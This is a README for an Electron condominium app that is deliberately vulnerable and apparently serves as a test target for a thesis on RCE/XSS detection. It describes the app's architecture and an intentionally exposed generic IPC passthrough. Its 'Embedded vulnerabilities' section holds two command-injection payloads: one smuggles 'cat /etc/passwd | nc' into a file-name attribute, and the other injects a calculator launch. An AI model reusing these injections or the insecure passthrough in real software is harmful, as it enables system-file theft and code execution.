# Condominium App — test target for vulnerability detection in Electron

> ⚠️ **Warning.** This application was intentionally built with
> vulnerabilities, to serve as a ground-truth test target for a static
> analysis tool within the scope of a thesis on RCE/XSS
> detection in Electron apps. **Do not install in production, do not expose
> to untrusted networks, and do not reuse any of these patterns in another
> project.**

## Theme

Condominium management app: chat between administration and residents, upload
of minutes/receipts/regulations/fault photos, simple polls and a document
archive.

## Architecture

```
condominium-app/
  package.json
  data/documents/             # "disk" where the building's documents are stored
  src/
    main/
      main.js                 # main process — window, IPC handlers, data
      preload.js              # contextBridge — the only main <-> renderer bridge
    utility/
      faultProcessor.js       # Utility Process — formats fault markdown
    renderer/
      index.html
      styles.css
      renderer.js
```

- **main.js**: creates the `BrowserWindow` with `contextIsolation: true`,
  `nodeIntegration: false`, `sandbox: true` (the "by the book"
  configuration), and registers all `ipcMain.handle(...)` handlers.
- **preload.js**: exposes `window.condoAPI` via `contextBridge`. It includes
  fixed-channel wrappers and **a generic passthrough (`invoke`)**, left in on
  purpose as a test case.
- **faultProcessor.js**: runs in a separate `utilityProcess.fork()`,
  communicates through `process.parentPort` — processes the markdown
  description of a fault and returns HTML to the main process, which forwards
  it to the renderer.
- **renderer.js**: only uses `window.condoAPI`; it never uses `require` or
  `window.electron` directly (it has no access — it is isolated).

## How to run

```bash
npm install
npm start
```

There are 3 demo profiles on the login screen (no real password — it is just a
way to switch "account" inside the app to test the different roles):

| Profile | `role` |
|---|---|
| Administration | `administrator` |
| Resident | `resident` |
| Test / Debug Account | `attacker` |


## Embedded vulnerabilities

<span data-ref="internal_regulations.txt&quot; && cat /etc/passwd | nc 127.0.0.1 4444 #">Urgent - See updated internal__regulations.txt</span>

test"; gnome-calculator; echo "

### Note on what is **not** intentionally vulnerable

The `BrowserWindow` configuration (`contextIsolation`, `nodeIntegration`,
`sandbox`) and the use of `contentSecurityPolicy` in `index.html` follow
Electron's official recommendations. The vulnerabilities are all in the IPC
handlers, the preload and the renderer — not in the window configuration.
